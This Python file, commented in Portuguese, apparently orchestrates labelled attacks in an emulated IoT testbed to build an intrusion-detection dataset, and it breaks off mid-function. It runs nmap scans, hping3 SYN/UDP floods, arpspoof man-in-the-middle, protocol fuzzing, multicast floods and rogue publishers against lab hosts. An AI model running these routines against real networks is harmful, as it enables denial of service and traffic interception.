#!/usr/bin/env python3
# =====================================================================
# Orquestrador de ataques EMULADO (D2) — roda DENTRO do container atacante
# (10.0.0.102), espelho do attacks/orchestrator.py do D1.
#
# Diferenças vs. D1 (só o ambiente muda, NÃO a lógica/assinaturas):
#   - SEM gate de relógio (host único, sem skew entre placas).
#   - arpspoof usa a interface do container ($IFACE, default eth0) — no D1 era wlan0.
#   - os scripts rogue ficam ao lado deste arquivo (/opt).
# Mesmas 8 classes, mesmos comandos/portas/multicast, mesmo schema de labels.
#
# MODO ACELERADO (time_scale: k no YAML, gerado por gen_campaign_emu.sh):
#   janelas e intervalos já vêm divididos por k no YAML; aqui as TAXAS sobem k vezes
#   (hping3 pps, rogue publisher, ritmo do fuzzing) e os rótulos saem com ms.
#   NÃO escalam (limitação a documentar): nmap (ritmo dado pelo RTT), arpspoof
#   (intervalo fixo de 2 s do dsniff), discovery flood (já é taxa máxima) e o tempo
#   de arranque das ferramentas (sessão do rogue, processo do nmap).
#
# v6 (10/12/2026, docs/v6/PLANO-V6.md §2.3 item 1; aditivo): chaves opcionais da campanha
#   wifi_rtt_jitter_ms, wifi_rtt_dist e dos_delay_curve mudam o netem do atacante SÓ durante as
#   janelas de dos_flood (ver _dos_netem). Sem essas chaves o comportamento é o da v5 (md5 6c3d0454).
# =====================================================================
import re
import os, sys, time, csv, subprocess, signal, argparse, datetime, socket, json, yaml

IFACE = os.environ.get("IFACE", "eth0")
K = 1.0   # time_scale da campanha (definido em main)
_CFG = {}  # campanha carregada (p/ attack_proto ler wifi_rtt_ms)
HERE = os.path.dirname(os.path.abspath(__file__))

# Cap de egress POR CLASSE (byte-rate do tbf) p/ os proto_attack (zenoh-pico-*). Sem cap, o
# bridge Docker não tem o gargalo de Wi-Fi do D1: o 1o run mandou ~45k pps / ~6 MB/s e o tcpdump
# dropou 70% no D: (mount lento). Como os 6 binários variam de 49 B a 64 KB/pacote, UM cap único
# daria pps absurdamente diferentes por classe — então é por classe. Derivado das taxas-piloto do
# D1 (pkts/5s em gen_campaign_3d.py) x tamanho médio medido localmente, com TETO de ~1,5 MB/s por
# classe (limite de escrita do D:). Classes de pacote grande (fragbomb/memory) ficam no teto ->
# pps < D1 (documentado: carga oferecida = variável controlada, como a calibração de pps do
# dos_flood/discovery_flood). Override p/ calibração via env PROTO_EGRESS_RATES (JSON {bin:"Nmbit"}).
PROTO_RATES = {
    "proto_fuzzer":     "2500kbit",   # ~1000 B/pkt -> ~300 pps (D1 ~300)
    "attack_memory":    "2mbit",      # datagrama 64KB fragmenta -> ~140-170 pps no fio (D1 ~140)
    "attack_fragbomb":  "12mbit",     # teto ~1,5 MB/s -> ~1200 pps (D1 8800: throttled no teto)
    "attack_keepalive": "2500kbit",   # medido 0 local (reconferir com broker UDP ligado)
    "attack_sequence":  "5mbit",      # 49 B/pkt -> ~12,7k pps (D1 ~12,4k) — classe de maior pps
    "attack_timestamp": "4500kbit",   # 77 B/pkt -> ~7,3k pps (D1 ~6,8k)
}
# Wi-Fi emulado (05/12): os tetos acima são do disco D:, não do físico. PROTO_NO_CAPS=1 zera todos;
# o cenário passa então os tetos calibrados no piloto por PROTO_EGRESS_RATES (taxa do físico por classe).
if os.environ.get("PROTO_NO_CAPS"):
    PROTO_RATES.clear()
try:
    PROTO_RATES.update(json.loads(os.environ.get("PROTO_EGRESS_RATES", "") or "{}"))
except Exception as _e:
    sys.stderr.write("PROTO_EGRESS_RATES inválido (%s) — usando defaults\n" % _e)

def _tc(args):
    # tc com timeout: um 'tc' nunca deve pendurar, mas pós-suspensão do WSL2 um syscall
    # de rede pode travar. timeout=10 garante que egress_root sempre retorna.
    try:
        return subprocess.run(["tc"] + args, capture_output=True, text=True, timeout=10)
    except subprocess.TimeoutExpired:
        print("   tc TIMEOUT: %s" % " ".join(args), flush=True)
        class _R:  # objeto mínimo compatível
            returncode = 1; stderr = "timeout"
        return _R()

NETEM_DISTS = ("uniform", "normal", "pareto", "paretonormal")

def _netem_args(rtt, jitter=0.0, dist=""):
    # Argumentos do netem: "delay Xms" (como antes) ou, v6, "delay Xms Yms [distribution D]".
    # Sem jitter o resultado é idêntico ao da v5. "uniform" é o padrão do netem e não tem tabela
    # em /usr/lib/tc, então não é passado explicitamente. Distribuição sem jitter é ignorada.
    args = ["netem", "delay", "%gms" % rtt]
    jitter = float(jitter or 0)
    dist = str(dist or "").strip().lower()
    if jitter > 0:
        args += ["%gms" % jitter]
        if dist and dist != "uniform":
            args += ["distribution", dist]
    elif dist and dist != "uniform":
        print("   netem: distribuição %s ignorada (jitter 0)" % dist, flush=True)
    return args

def egress_root(rate, rtt, jitter=0.0, dist=""):
    # (re)monta a qdisc raiz da IFACE: tbf(rate)+netem(rtt) filho, só netem, ou nada.
    # v6: jitter (ms) e distribuição do netem opcionais; com jitter=0 o comportamento é o da v5.
    _tc(["qdisc", "del", "dev", IFACE, "root"])
    if dist and str(dist).strip().lower() not in NETEM_DISTS:
        print("   netem: distribuição %r desconhecida (aceitas: %s); ignorada"
              % (dist, ", ".join(NETEM_DISTS)), flush=True)
        dist = ""
    if float(jitter or 0) > 0:
        net = _netem_args(max(float(rtt or 0), 0.0), jitter, dist)
        if rate:
            m_ = re.match(r"^\s*([0-9.]+)\s*(k|m)?bit\s*$", str(rate).lower())
            bps_ = float(m_.group(1)) * {"k": 1e3, "m": 1e6, None: 1.0}[m_.group(2)] if m_ else 0
            burst_ = "%db" % max(4000, int(bps_ / 8 / 100))
            r1 = _tc(["qdisc", "add", "dev", IFACE, "root", "handle", "1:", "tbf",
                      "rate", rate, "burst", burst_, "latency", "50ms"])
            if r1.returncode != 0:
                print("   tbf %s FALHOU: %s" % (rate, r1.stderr.strip()), flush=True); return False
            r2 = _tc(["qdisc", "add", "dev", IFACE, "parent", "1:1", "handle", "10:"] + net)
        else:
            r2 = _tc(["qdisc", "add", "dev", IFACE, "root"] + net)
        if r2.returncode != 0:
            print("   netem %s FALHOU: %s" % (" ".join(net), r2.stderr.strip()), flush=True); return False
        return True
    if rate:
        # burst = 10 ms da taxa (mínimo 4 kB): com 4 kB fixos o tbf não sustenta dezenas de Mbit/s
        # (FragBomb do físico = 45 Mbit/s).
        m_ = re.match(r"^\s*([0-9.]+)\s*(k|m)?bit\s*$", str(rate).lower())
        bps_ = float(m_.group(1)) * {"k": 1e3, "m": 1e6, None: 1.0}[m_.group(2)] if m_ else 0
        burst_ = "%db" % max(4000, int(bps_ / 8 / 100))
        r1 = _tc(["qdisc", "add", "dev", IFACE, "root", "handle", "1:", "tbf",
                  "rate", rate, "burst", burst_, "latency", "50ms"])
        if r1.returncode != 0:
            print("   tbf %s FALHOU: %s" % (rate, r1.stderr.strip()), flush=True); return False
        if rtt > 0:
            _tc(["qdisc", "add", "dev", IFACE, "parent", "1:1", "handle", "10:",
                 "netem", "delay", "%gms" % rtt])
        return True
    if rtt > 0:
        _tc(["qdisc", "add", "dev", IFACE, "root", "netem", "delay", "%gms" % rtt])
    return True

def ts():
    return datetime.datetime.now().isoformat(timespec="seconds" if K == 1 else "milliseconds")

def log_label(path, row):
    new = not os.path.exists(path)
    with open(path, "a", newline="") as f:
        w = csv.writer(f)
        if new:
            w.writerow(["inicio", "fim", "protocolo", "tipo", "ferramenta", "alvo", "porta", "rotulo"])
        w.writerow(row)

# ---------------- ataques (idênticos ao D1) ----------------

def _run_for(cmd, dur_s):
    p = subprocess.Popen(cmd, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    try:
        time.sleep(dur_s if dur_s > 0 else 1)
    finally:
        try:
            p.send_signal(signal.SIGINT); time.sleep(0.5 / K); p.terminate(); p.wait(timeout=2)
        except Exception:
            p.kill()

def attack_benign(a, dur_s):
    time.sleep(dur_s if dur_s > 0 else 60)

def attack_host_discovery(a, dur_s):
    rede = a.get("rede", "10.0.0.0/24")
    end = time.time() + max(dur_s, 1)
    while time.time() < end:
        subprocess.run(["nmap", "-n", "-sn", rede],
                       stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
        if dur_s <= 0:
            break

def attack_port_scan(a, dur_s):
    alvo = a["alvo"]
    end = time.time() + max(dur_s, 1)
    # taxa_min / taxa_max (sondas/s, opcionais): fixam o ritmo do nmap (--min-rate/--max-rate),
    # como o dos_flood já é calibrado por pps. Sem os campos, o nmap segue o próprio controle de
    # congestionamento (comportamento original; no D2-wifi isso deu ~0,4x a taxa do D1).
    rate = []
    if a.get("taxa_min"): rate += ["--min-rate", str(int(float(a["taxa_min"]) * K))]
    if a.get("taxa_max"): rate += ["--max-rate", str(int(float(a["taxa_max"]) * K))]
    while time.time() < end:
        subprocess.run(["nmap", "-n", "-sT"] + rate + ["-p", "1-10000", alvo],
                       stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
        subprocess.run(["nmap", "-n", "-sU", "-p", "7446,7447,8888", alvo],
                       stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
        if dur_s <= 0:
            break

def _hping_paced(base, alvo, target, dur_s):
    """hping3 em LAÇO FECHADO: blocos de ~5 s, reajustando o -i para a taxa acumulada seguir
    `target`. O hping3 espaça os pacotes com sleep do intervalo pedido, e na VM do WSL2 esse
    sleep dura 100-270 us a mais, variando com a carga; um -i fixo não acerta a taxa.
    Porta de origem CONTÍNUA entre blocos (-s): o hping3 incrementa a porta a cada pacote a partir
    de uma base aleatória em 1024-3023. Reiniciar o processo sem -s repetia as mesmas portas a
    cada 5 s e o nfstream juntava ~9 pacotes por fluxo (num hping3 único, como no D1, a porta só
    se repete após ~37 s e cada pacote é um fluxo).
    ROBUSTEZ (07/11, fatia 9 do D2 XRCE): uma travada de alguns segundos no container fez o laço
    estimar um atraso por pacote enorme e mandar o hping3 a -i u1 (~10 mil pkt/s). A contagem do
    hping3 se perdia quando ele demorava a sair (kill), e o laço oscilou entre 1 e 10 mil pkt/s:
    358 mil pacotes na rede para 212 mil contados, e portas repetidas (fluxos de 3-5 pacotes).
    Agora: (1) conta o que de fato saiu, pelo contador de TX da interface; (2) a taxa de cada bloco
    segue o alvo corrigindo o atraso acumulado em ~20 s, entre 0,8x e 1,25x o alvo, e o -i nunca fica abaixo do intervalo de 3x o alvo; (3) o atraso
    por pacote só é reestimado em blocos normais (duração e contagem dentro do esperado), suavizado
    e limitado a 600 us. Teste com travada forçada (docker pause de 4 s): sem rajadas.
    CORREÇÃO (09/11, fatia 2 do D3 completo): no SYN flood TCP (Zenoh), o contador de TX inclui o
    RST que o kernel do atacante manda a cada SYN-ACK do broker, então o laço contava 2 pacotes por
    SYN e segurava o hping3 em ~0,8x o alvo (DoS-Light Zenoh: 383 SYN/s para 477). Agora desconta
    os RSTs do kernel (Tcp OutRsts de /proc/net/snmp, que é por namespace de rede). No UDP (XRCE)
    não há resposta e nada muda."""
    import re, random
    def tx():
        try:
            return int(open("/sys/class/net/%s/statistics/tx_packets" % IFACE).read())
        except Exception:
            return None
    def rsts():   # RSTs que o kernel do atacante já mandou (resposta aos SYN-ACK do SYN flood)
        try:
            ls = [l.split() for l in open("/proc/net/snmp") if l.startswith("Tcp:")]
            return int(ls[1][ls[0].index("OutRsts")])
        except Exception:
            return None
    t_start = time.time(); end = t_start + dur_s; sent = 0
    over = 0.0   # v6.2 piloto (ADENDO-v6.1 seção 23): palpite inicial do atraso por pacote; era 250e-6
    sport = 1024 + random.randrange(2000)          # mesma faixa da base aleatória do hping3
    while True:
        now = time.time(); left = end - now
        if left < 0.2:
            break
        chunk = min(1.0 if sent == 0 and now - t_start < 0.5 else 5.0, left)   # v6.2 piloto: 1º bloco curto
        err = target * (now - t_start) - sent                                 # atraso acumulado (pacotes)
        want = target + err / 20.0                                            # corrige em ~20 s, sem oscilar
        want = min(max(want, 0.8 * target), 1.25 * target)                    # sem rajadas nem paradas
        iu = max(int(1e6 / (3.0 * target)), int((1.0 / want - over) * 1e6))   # piso: nunca > 3x o alvo
        tx0 = tx(); r0 = rsts(); tp = time.time()
        p = subprocess.Popen(base + ["-s", str(sport), "-i", "u%d" % iu, alvo], stdout=subprocess.PIPE,
                             stderr=subprocess.STDOUT, text=True)
        time.sleep(chunk)
        p.send_signal(signal.SIGINT); run = time.time() - tp                   # duração real do bloco
        try:
            out = p.communicate(timeout=10)[0]
        except Exception:
            p.kill(); out = p.communicate()[0]
        tx1 = tx(); r1 = rsts()
        m = re.search(r"(\d+) packets transmitted", out or "")
        nh = int(m.group(1)) if m else None                                    # contagem do hping3
        n = (tx1 - tx0) if (tx0 is not None and tx1 is not None) else (nh or 0)  # o que saiu
        if tx0 is not None and tx1 is not None and r0 is not None and r1 is not None:
            n = max(n - (r1 - r0), 0)                                          # só os do hping3
        sent += n
        sport = (sport + (nh if nh is not None else n)) % 65536 or 1  # continua a sequência de portas
        exp = run / (iu / 1e6 + over)
        # v6 fase 2 (B6, 11/12): o teto da contagem "normal" é o máximo físico do -i pedido (atraso por
        # pacote ZERO), não 1,4x o esperado com o palpite atual. Na OVH o hping3 atrasa só ~31 us além
        # do -i; com o palpite inicial de 250 us o 1º bloco do DoS-Heavy passava de 1,4x, nunca era
        # "normal", o atraso nunca se ajustava e a taxa ficava em 2.046 pps (1,155x). O piso 0,7x
        # (pega travadas) não muda. Original: nh <= 1.4 * exp (orchestrator_emu.py.orig-v6fase2).
        normal = abs(run - chunk) < 0.3 and nh and 0.7 * exp <= nh <= 1.05 * run / (iu / 1e6)   # sem travada
        if normal:
            over = 0.3 * over + 0.7 * min(max(run / nh - iu / 1e6, 0.0), 600e-6)
    el = time.time() - t_start
    print("   hping3 em laço fechado: %d pacotes em %.1fs = %.0f pps (alvo %.0f)"
          % (sent, el, sent / max(el, 1e-3), target), flush=True)

def _parse_curve(curve):
    """dos_delay_curve da campanha -> lista ordenada [(pps, atraso_ms)]. Aceita lista de pares
    ([[477, 2.4], [1797, 3.1]]), lista de dicts ({pps:, ms:}) ou texto "477:2.4,1797:3.1"."""
    if not curve:
        return []
    pts = []
    if isinstance(curve, str):
        for it in curve.replace(";", ",").split(","):
            if it.strip():
                p_, d_ = it.split(":")
                pts.append((float(p_), float(d_)))
    else:
        for it in curve:
            if isinstance(it, dict):
                pts.append((float(it["pps"]), float(it["ms"])))
            else:
                pts.append((float(it[0]), float(it[1])))
    return sorted(pts)

def _curve_delay(pts, pps):
    # interpolação linear em pps; fora da faixa, o valor da ponta (sem extrapolar)
    if not pts:
        return None
    if pps <= pts[0][0]:
        return pts[0][1]
    if pps >= pts[-1][0]:
        return pts[-1][1]
    for (p0, d0), (p1, d1) in zip(pts, pts[1:]):
        if p0 <= pps <= p1:
            return d0 if p1 == p0 else d0 + (d1 - d0) * (pps - p0) / (p1 - p0)
    return pts[-1][1]

def _dos_netem(a):
    """v6 (item 2 do PLANO-V6): atraso de saída do atacante SÓ na janela de dos_flood.
    Chaves da campanha (todas opcionais; sem elas devolve None e nada muda):
      wifi_rtt_jitter_ms  jitter do netem (ms) aplicado só nas janelas de dos_flood
      wifi_rtt_dist       distribuição do netem (uniform|normal|pareto|paretonormal; exige jitter)
      dos_delay_curve     pares pps -> atraso médio (ms) (opção B); consultada com a taxa_pps_efetiva
                          da janela (taxa do D1, SEM o fator k; sem ela, taxa_pps). Sem curva, o
                          atraso médio é o wifi_rtt_ms da campanha.
    A curva depende só da taxa oferecida, não do rótulo: Heavy e Light passam pelo mesmo modelo.
    No benigno o netem continua sem jitter (o jitter reordenaria o TCP do atacante)."""
    jit = float(_CFG.get("wifi_rtt_jitter_ms", 0) or 0)
    dist = str(_CFG.get("wifi_rtt_dist", "") or "")
    pts = _parse_curve(_CFG.get("dos_delay_curve"))
    if jit <= 0 and not pts:
        return None
    base = float(_CFG.get("wifi_rtt_ms", 0) or 0)
    pps = float(a.get("taxa_pps_efetiva", 0) or 0) or float(a.get("taxa_pps", 0) or 0)
    d = _curve_delay(pts, pps) if pts else base
    return {"rtt": d, "jitter": jit, "dist": dist, "base": base, "pps": pps, "curva": bool(pts)}

def attack_dos_flood(a, dur_s):
    nm = _dos_netem(a)
    if nm is None:
        return _attack_dos_flood(a, dur_s)
    ok = egress_root("", nm["rtt"], nm["jitter"], nm["dist"])
    print("   netem DoS %s: atraso %.3f ms%s%s (pps %.0f%s)%s" % (
        IFACE, nm["rtt"], (" jitter %.3f ms" % nm["jitter"]) if nm["jitter"] > 0 else "",
        (" dist %s" % nm["dist"]) if nm["dist"] and nm["jitter"] > 0 else "",
        nm["pps"], ", curva" if nm["curva"] else "", "" if ok else " FALHOU"), flush=True)
    try:
        return _attack_dos_flood(a, dur_s)
    finally:
        egress_root("", nm["base"])   # volta ao netem do benigno (sem jitter), como na v5
        print("   netem %s: de volta a %.2f ms" % (IFACE, nm["base"]), flush=True)

def _attack_dos_flood(a, dur_s):
    alvo = a["alvo"]; porta = str(a.get("porta", 7447))
    transp = a.get("transporte", "tcp"); pps = int(a.get("taxa_pps", 1000) * K)
    base = ["hping3", "-q", "-2" if transp == "udp" else "-S", "-p", porta]
    # taxa_pps_efetiva (D2): taxa MEDIDA no D1 (calibração da carga oferecida, ver
    # gen_campaign_emu.sh). Sem ela: -i nominal, como no D1.
    eff = float(a.get("taxa_pps_efetiva", 0) or 0) * K
    if eff > 0:
        _hping_paced(base, alvo, eff, dur_s)
        return
    iu = max(1, int(1_000_000 / pps))
    _run_for(base + ["-i", "u%d" % iu, alvo], dur_s)

def attack_mitm_arp(a, dur_s):
    n1, n2 = a["alvo_par"]
    subprocess.run(["sysctl", "-w", "net.ipv4.ip_forward=1"],
                   stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    procs = [subprocess.Popen(["arpspoof", "-i", IFACE, "-t", t, g],
                              stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
             for (t, g) in ((n1, n2), (n2, n1))]
    try:
        time.sleep(dur_s if dur_s > 0 else 60)
    finally:
        for p in procs:
            try:
                p.terminate(); p.wait(timeout=2)
            except Exception:
                p.kill()

def attack_fuzzing(a, dur_s):
    alvo = a["alvo"]; porta = int(a.get("porta", 7447)); transp = a.get("transporte", "tcp")
    end = time.time() + max(dur_s, 1)
    while time.time() < end:
        try:
            if transp == "udp":
                s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
                for _ in range(50):
                    s.sendto(os.urandom(8 + int.from_bytes(os.urandom(1), "big") * 2), (alvo, porta))
                s.close()
            else:
                s = socket.socket(socket.AF_INET, socket.SOCK_STREAM); s.settimeout(max(0.01, 1.0 / K))
                s.connect((alvo, porta))
                for _ in range(20):
                    s.sendall(os.urandom(8 + int.from_bytes(os.urandom(1), "big") * 2))
                s.close()
        except Exception:
            pass
        time.sleep(0.05 / K)

def attack_discovery_flood(a, dur_s):
    import math, random as _rnd
    maddr = a["multicast_addr"]; porta = int(a["multicast_porta"])
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    s.setsockopt(socket.IPPROTO_IP, socket.IP_MULTICAST_TTL, 2)
    end = time.time() + max(dur_s, 1)
    # taxa_pps (D2): no D1 o flood "na taxa máxima" saiu limitado pelo tempo de ar do Wi-Fi
    # (~400 pps medidos); no D2 a taxa máxima depende da CPU livre. Com taxa_pps o envio é
    # cadenciado por prazo absoluto (× k no modo acelerado). Sem taxa_pps: taxa máxima.
    pps = float(a.get("taxa_pps", 0) or 0) * K
    nxt = time.time()
    while time.time() < end:
        try:
            s.sendto(os.urandom(20 + int.from_bytes(os.urandom(1), "big") % 180), (maddr, porta))
        except Exception:
            time.sleep(0.01)
        if pps > 0:
            nxt += 1.0 / pps
            dt = nxt - time.time()
            if dt > 0: time.sleep(dt)
            elif dt < -0.5: nxt = time.time()   # atrasou muito: realinha, sem rajada
    # VARIANTE B (04/12), cauda da inundação como no D1 (run4, sem-ruído): o atacante físico manda
    # na taxa máxima e, quando o laço para aos 120 s, a fila do Wi-Fi ainda escoa. Na captura a
    # inundação passa dos 120 s e o nfstream (active_timeout 120 s) abre um fluxo curto com a MESMA
    # porta de origem: 54 das 63 janelas do D1 têm essa cauda (pacotes: p5 4, p10 5, p20 6, p30 10,
    # p40 12, p50 17, p60 27, p70 35, p80 67, p90 146, p95 212, máx 319; mediana 30 ms). No D2 o envio
    # cadenciado não forma fila e termina em 119,997 s (cauda em 6 de 60 janelas). Aqui: depois do
    # laço, com a probabilidade do D1 (54/63), o mesmo socket manda sem cadência um resto com o
    # tamanho sorteado da distribuição do D1 (interpolação log-linear entre os percentis).
    # Por protocolo (chaves cauda_prob / cauda_q do ataque na campanha; padrão = XRCE do D1):
    #   XRCE  (239.255.0.1:7400): 54/63 janelas, percentis acima.
    #   Zenoh (224.0.0.224:7446): 57/61 janelas; p0 3, p5 4, p10 9, p20 13, p30 15, p40 19, p50 29,
    #   p60 38, p70 45, p80 142, p90 238, p95 747, máx 980 pacotes (mediana 35 ms).
    P = [0.0, .05, .1, .2, .3, .4, .5, .6, .7, .8, .9, .95, 1.0]
    Q = [int(x) for x in (a.get("cauda_q") or [3, 4, 5, 6, 10, 12, 17, 27, 35, 67, 146, 212, 319])]
    if len(Q) != len(P):
        raise SystemExit("cauda_q precisa de %d percentis" % len(P))
    if pps > 0 and _rnd.random() < float(a.get("cauda_prob", 54.0 / 63.0)):
        u = _rnd.random()
        k = max(i for i in range(len(P) - 1) if P[i] <= u)
        f = (u - P[k]) / (P[k + 1] - P[k])
        n_tail = int(round(math.exp(math.log(Q[k]) + f * (math.log(Q[k + 1]) - math.log(Q[k])))))
        for _ in range(n_tail + 1):            # +1: o 1º pacote ainda pode cair no fluxo longo
            try:
                s.sendto(os.urandom(20 + int.from_bytes(os.urandom(1), "big") % 180), (maddr, porta))
            except Exception:
                break
    s.close()

def attack_rogue_publisher(a, dur_s):
    proto = a.get("protocolo_alvo", "zenoh"); dur = max(dur_s, 1)
    if proto == "zenoh":
        cmd = ["python3", os.path.join(HERE, "rogue_zenoh.py"),
               "--router", a.get("router", "tcp/10.0.0.101:7447"),
               "--keyexpr", a.get("keyexpr", "testbed/telemetry"),
               "--duration", str(dur), "--rate", str(a.get("taxa_pps", 10) * K),
               "--node-id", str(a.get("node_forjado", 99))]
    else:
        cmd = ["python3", os.path.join(HERE, "rogue_xrce.py"),
               "--agent", a.get("alvo", "10.0.0.101"),
               "--port", str(a.get("porta", 8888)),
               "--duration", str(dur), "--rate", str(a.get("taxa_pps", 10) * K),
               "--node-id", str(a.get("node_forjado", 255))]
    subprocess.run(cmd)

def attack_proto(a, dur_s):
    # Ataques de PROTOCOLO do NetSecBed (zenoh-pico-*): binário C de socket puro em
    # /opt/bin (compilado na imagem), alvo por argv <ip> <porta> <arg3>. Espelho EXATO
    # do proto_attack do D1 (attacks/orchestrator.py): re-spawna o binário até a janela
    # acabar. NÃO escala com k (taxa é do próprio binário) — como nmap/arpspoof; aqui k=1.
    binp = os.path.join("/opt/bin", a["bin"])
    # v6 (c3-discpoison): no DiscoveryPoison fisico (run6-dp) o atacante NAO respondia na 7400
    # (ICMP port-unreachable). A classe e dirigida pela sonda do broker (discpoison_prober.py), nao
    # pelo responder reativo deste binario, que no emulado v5 abria 7400 e devolvia 106 B. Com
    # DISCPOISON_NO_RESPONDER=1 a janela de attack_discovery_poison vira espera passiva: o atacante
    # fica mudo na 7400, o quadro de 70 B da sonda sai e so volta o ICMP, como no fisico. Aditivo:
    # sem a variavel, o comportamento antigo (sobe o responder) e mantido.
    if os.environ.get("DISCPOISON_NO_RESPONDER", "") not in ("", "0") \
            and "discovery_poison" in str(a.get("bin", "")):
        print("   discovery_poison: responder suprimido (DISCPOISON_NO_RESPONDER); atacante mudo na 7400",
              flush=True)
        time.sleep(max(dur_s, 1))
        return
    # argv flexível: os xrce-dds-* usam "args" (<agent_ip> <port>, ou só <ip> no discovery_poison);
    # os zenoh-pico-* usam a forma legada <ip> <porta> <arg3>. Espelha o attacks/orchestrator.py do D1.
    if a.get("args") is not None:
        argv = [binp] + [str(x) for x in a["args"]]
    else:
        argv = [binp, str(a["alvo"]), str(a.get("porta", 7447)), str(a.get("arg3", 4))]
    rate = PROTO_RATES.get(a.get("bin"), "")
    rtt = float(_CFG.get("wifi_rtt_ms", 0) or 0)
    if rate:
        egress_root(rate, rtt)
        print("   cap egress %s: tbf %s%s" % (a["bin"], rate,
              (" + netem %.2fms" % rtt) if rtt > 0 else ""), flush=True)
    try:
        end = time.time() + max(dur_s, 1)
        while time.time() < end:
            try:
                p = subprocess.Popen(argv, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
            except Exception as e:
                print("   proto_attack não lançou %s: %s" % (a.get("bin"), e), flush=True); return
            while time.time() < end and p.poll() is None:
                time.sleep(0.2)
            if p.poll() is None:
                p.send_signal(signal.SIGINT)
                try:
                    p.wait(timeout=2)
                except Exception:
                    p.kill()
    finally:
        if rate:
            egress_root("", rtt)   # volta p/ netem-only (latência do benigno)

ATTACKS = {
    "benign": attack_benign,
    "host_discovery": attack_host_discovery,
    "port_scan": attack_port_scan,
    "dos_flood": attack_dos_flood,
    "mitm_arp": attack_mitm_arp,
    "fuzzing": attack_fuzzing,
    "discovery_flood": attack_discovery_flood,
    "rogue_publisher": attack_rogue_publisher,
    "proto_attack": attack_proto,
}

def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("campaign")
    ap.add_argument("--labels", default="labels.csv")
    ap.add_argument("--pilot", action="store_true", help="roda em sequência AGORA (ignora horários)")
    ap.add_argument("--pilot-min", type=float, default=1.0)
    args = ap.parse_args()

    cfg = yaml.safe_load(open(args.campaign))
    global K, _CFG
    _CFG = cfg
    K = float(cfg.get("time_scale", 1) or 1)
    NO_SKIP = bool(os.environ.get("PROTO_NO_SKIP"))
    proto = {"xrce": "XRCE-DDS", "zenoh": "Zenoh"}.get(cfg.get("protocolo", ""), cfg.get("protocolo", "?"))
    print("== D2 Campanha: %s | protocolo: %s | alvo: %s | k=%g ==" % (cfg["campanha"], proto, cfg["gateway_ip"], K), flush=True)
    # Baseline de egress do atacante = netem (latência do Wi-Fi do D1, cfg.wifi_rtt_ms) durante o
    # benigno. Cada proto_attack (zenoh-pico-*) troca a raiz por tbf(cap-da-classe)+netem só na sua
    # janela e volta a netem-only no fim (ver attack_proto / PROTO_RATES). O cap por classe emula a
    # taxa no fio do D1 e mantém a captura SEM perda (o 1o run sem cap dropou ~70% no D:).
    rtt = float(cfg.get("wifi_rtt_ms", 0) or 0)
    if rtt > 0:
        egress_root("", rtt)
        print("   netem %s: atraso %.2f ms (baseline benigno; cap por classe nas janelas de ataque)"
              % (IFACE, rtt), flush=True)
    # v6: modelo de atraso só nas janelas de dos_flood (ver _dos_netem). Só registra; nada muda aqui.
    if float(cfg.get("wifi_rtt_jitter_ms", 0) or 0) > 0 or cfg.get("dos_delay_curve"):
        print("   v6 DoS: jitter %s ms, dist %s, curva %s (só nas janelas de dos_flood)"
              % (cfg.get("wifi_rtt_jitter_ms", 0), cfg.get("wifi_rtt_dist", "") or "-",
                 _parse_curve(cfg.get("dos_delay_curve")) or "-"), flush=True)

    # ONLY_ROTULOS / SKIP_ROTULOS (regex sobre o rótulo): a rodada Wi-Fi corre a MESMA campanha em duas
    # fatias paralelas — a principal (meio com contenção) pula as janelas de inundação que o meio emulado
    # não comporta, e a fatia "meio desligado" roda só elas. Na principal a janela pulada fica RESERVADA:
    # o atacante não envia nada, mas o rótulo (início/fim) é gravado, porque a emenda (splice_windows.py)
    # troca esse intervalo pelo da outra fatia casando a i-ésima janela de cada lado.
    only_re = re.compile(os.environ["ONLY_ROTULOS"]) if os.environ.get("ONLY_ROTULOS") else None
    skip_re = re.compile(os.environ["SKIP_ROTULOS"]) if os.environ.get("SKIP_ROTULOS") else None
    for a in cfg["ataques"]:
        rot = str(a.get("rotulo", ""))
        if only_re and not only_re.search(rot):
            print("FORA-DA-FATIA %s (%s) %s" % (a["tipo"], rot, a.get("inicio", "")), flush=True)
            continue
        reservada = bool(skip_re and skip_re.search(rot))
        dur_s = float(args.pilot_min if args.pilot else a["duracao_min"]) * 60
        if K == 1:
            dur_s = int(dur_s)
        if not args.pilot:
            ini_s = str(a["inicio"])
            t0 = datetime.datetime.strptime(ini_s, "%Y-%m-%d %H:%M:%S.%f" if "." in ini_s else "%Y-%m-%d %H:%M:%S")
            wait = (t0 - datetime.datetime.now()).total_seconds()
            if wait < -120 / K:
                # Janela vencida. PROTO_NO_SKIP: roda AGORA (back-to-back) em vez de pular —
                # resiliência à suspensão do host (WSL2): no retorno, as janelas atrasadas rodam
                # em sequência e o dataset sai COMPLETO. Sem a flag, mantém o pulo legado.
                if NO_SKIP:
                    print("ATRASADA %s (%s venceu %.0fs) -> roda agora" % (a["tipo"], a["inicio"], -wait), flush=True)
                else:
                    print("PULADA %s (%s já passou %.0fs)" % (a["tipo"], a["inicio"], -wait), flush=True)
                    continue
            elif wait > 0:
                # Espera à prova de skew: nunca dorme mais que a janela + margem e relê o relógio
                # em blocos — se ele pular pós-suspensão, sai assim que t0 passa (em vez de pendurar
                # horas num único time.sleep(wait) enorme, que foi o que travou o run de 18/11).
                cap = dur_s + 300
                print("Aguardando %s até %s (%.0fs%s)" % (a["tipo"], a["inicio"], wait,
                      "" if wait <= cap else ", limitado a %.0fs" % cap), flush=True)
                deadline = time.time() + min(wait, cap)
                while time.time() < deadline:
                    time.sleep(min(2.0, max(0.0, deadline - time.time())))
                    if (t0 - datetime.datetime.now()).total_seconds() <= 0:
                        break
        alvo = a.get("alvo") or a.get("alvo_par") or a.get("rede") \
            or a.get("multicast_addr") or "rede-benigna"
        ini = ts()
        print(">> INÍCIO %-14s (%s) alvo=%s por %.2fs rotulo=%s" % (a["tipo"], a["ferramenta"], alvo, dur_s, a.get("rotulo", "")), flush=True)
        try:
            if reservada:
                print("   RESERVADA (roda na fatia sem meio)", flush=True); time.sleep(max(dur_s, 1))
            else:
